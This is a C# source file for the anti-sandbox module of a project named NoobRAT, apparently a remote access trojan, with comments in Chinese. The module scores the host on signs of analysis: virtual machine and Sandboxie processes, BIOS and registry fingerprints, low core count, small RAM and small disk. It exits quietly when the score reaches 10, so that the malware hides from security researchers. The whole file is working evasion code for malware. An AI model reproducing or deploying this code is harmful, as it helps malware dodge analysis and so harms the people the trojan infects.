#if ANTISANDBOX
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace NoobRAT.Net
{
    /// <summary>
    /// 反沙箱评分检测：进程 / BIOS 指纹 / 注册表强键 / CPU / 内存 / 磁盘逐项打分，
    /// 总分 >= 10 判定为虚拟/分析环境，等待 3 秒后退出。
    /// 仅在编译时定义 ANTISANDBOX 符号时纳入编译；不勾选则整段代码被剔除。
    /// </summary>
    internal static class AntiSandbox
    {
        // 虚拟机工具进程（命中任一 +5）
        private static readonly string[] VmToolProcesses =
        {
            "vmtoolsd", "vboxservice", "vboxtray", "vboxclient",
            "prl_tools", "qemu-ga", "spice-vdagent", "xenstore"
        };

        // 沙箱软件进程（命中任一 +8）
        private static readonly string[] SandboxProcesses =
        {
            "sandboxie", "sandboxierpcss", "sbiesvc"
        };

        // BIOS / 主板指纹关键词（命中任一 +7）
        private static readonly string[] BiosKeywords =
        {
            "vmware", "vbox", "virtualbox", "qemu", "kvm", "xen", "hyper-v"
        };

        // 虚拟机增强组件注册表强键（存在任一 +7）
        private static readonly string[] VmRegKeys =
        {
            @"SOFTWARE\Oracle\VirtualBox Guest Additions",
            @"SOFTWARE\VMware, Inc.\VMware Tools",
            @"SYSTEM\CurrentControlSet\Services\VMTools"
        };

        // Sandboxie 注册表强键（存在任一 +6）
        private static readonly string[] SandboxieRegKeys =
        {
            @"SOFTWARE\Sandboxie",
            @"SYSTEM\CurrentControlSet\Services\SbieSvc",
            @"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\Sandboxie"
        };

        [StructLayout(LayoutKind.Sequential)]
        private struct MEMORYSTATUSEX
        {
            public uint dwLength;
            public uint dwMemoryLoad;
            public ulong ullTotalPhys;
            public ulong ullAvailPhys;
            public ulong ullTotalPageFile;
            public ulong ullAvailPageFile;
            public ulong ullTotalVirtual;
            public ulong ullAvailVirtual;
            public ulong ullAvailExtendedVirtual;
        }

        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern bool GlobalMemoryStatusEx(ref MEMORYSTATUSEX lpBuffer);

        /// <summary>评分入口：总分 >= 10 判定沙箱，等待 3 秒退出。</summary>
        public static void Check()
        {
            int score = 0;
            try { score += ScoreProcesses(); } catch { }
            try { score += ScoreBiosFingerprint(); } catch { }
            try { score += ScoreRegistry(); } catch { }
            try { score += ScoreCpu(); } catch { }
            try { score += ScoreRam(); } catch { }
            try { score += ScoreDisk(); } catch { }

            if (score >= 10)
            {
                Thread.Sleep(3000);
                Environment.Exit(0);
            }
        }

        // 1. 虚拟机工具进程 +5；沙箱进程 +8
        private static int ScoreProcesses()
        {
            var names = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            try
            {
                foreach (var p in Process.GetProcesses())
                {
                    try { names.Add(p.ProcessName); } catch { }
                    try { p.Dispose(); } catch { }
                }
            }
            catch { return 0; }

            int pts = 0;
            bool vmTool = false, sandbox = false;
            foreach (string n in names)
            {
                if (!vmTool && Array.IndexOf(VmToolProcesses, n) >= 0) { vmTool = true; pts += 5; }
                if (!sandbox && Array.IndexOf(SandboxProcesses, n) >= 0) { sandbox = true; pts += 8; }
                if (vmTool && sandbox) break;
            }
            return pts;
        }

        // 2. BIOS / 主板厂商标识含虚拟机指纹 +7
        private static int ScoreBiosFingerprint()
        {
            string hw = "";
            try
            {
                using (var key = Registry.LocalMachine.OpenSubKey(@"HARDWARE\DESCRIPTION\System\BIOS"))
                {
                    if (key == null) return 0;
                    string[] names =
                    {
                        "SystemManufacturer", "SystemProductName", "BIOSVendor",
                        "BIOSVersion", "BaseBoardManufacturer", "BaseBoardProduct"
                    };
                    var sb = new StringBuilder();
                    foreach (string nm in names)
                    {
                        object o = key.GetValue(nm);
                        if (o != null) sb.Append(' ').Append(o);
                    }
                    hw = sb.ToString().ToLowerInvariant();
                }
                foreach (string kw in BiosKeywords)
                {
                    if (hw.IndexOf(kw, StringComparison.Ordinal) >= 0) return 7;
                }
            }
            catch { }
            return 0;
        }

        // 3. 注册表强键：虚拟机增强组件 +7；Sandboxie +6
        private static int ScoreRegistry()
        {
            int pts = 0;

            foreach (string path in VmRegKeys)
            {
                try
                {
                    if (Registry.LocalMachine.OpenSubKey(path) != null) { pts += 7; break; }
                }
                catch { }
            }

            foreach (string path in SandboxieRegKeys)
            {
                try
                {
                    if (Registry.LocalMachine.OpenSubKey(path) != null) { pts += 6; break; }
                }
                catch { }
            }

            return pts;
        }

        // 4. CPU 核数：<=1 核 +5；2 核 +3；<=4 核 +1
        private static int ScoreCpu()
        {
            int cores = Environment.ProcessorCount;
            if (cores <= 1) return 5;
            if (cores == 2) return 3;
            if (cores <= 4) return 1;
            return 0;
        }

        // 5. 物理内存：<1.5G +6；<2.5G +4；<4G +2
        private static int ScoreRam()
        {
            var ms = new MEMORYSTATUSEX { dwLength = (uint)Marshal.SizeOf(typeof(MEMORYSTATUSEX)) };
            if (!GlobalMemoryStatusEx(ref ms)) return 0;
            double gb = ms.ullTotalPhys / 1073741824.0;
            if (gb < 1.5) return 6;
            if (gb < 2.5) return 4;
            if (gb < 4.0) return 2;
            return 0;
        }

        // 6. 系统盘总容量：<40G +5；<80G +3；<120G +1
        private static int ScoreDisk()
        {
            try
            {
                string root = Path.GetPathRoot(Environment.SystemDirectory);
                var di = new DriveInfo(root);
                if (!di.IsReady) return 0;
                double gb = di.TotalSize / 1073741824.0;
                if (gb < 40) return 5;
                if (gb < 80) return 3;
                if (gb < 120) return 1;
            }
            catch { }
            return 0;
        }
    }
}
#endif
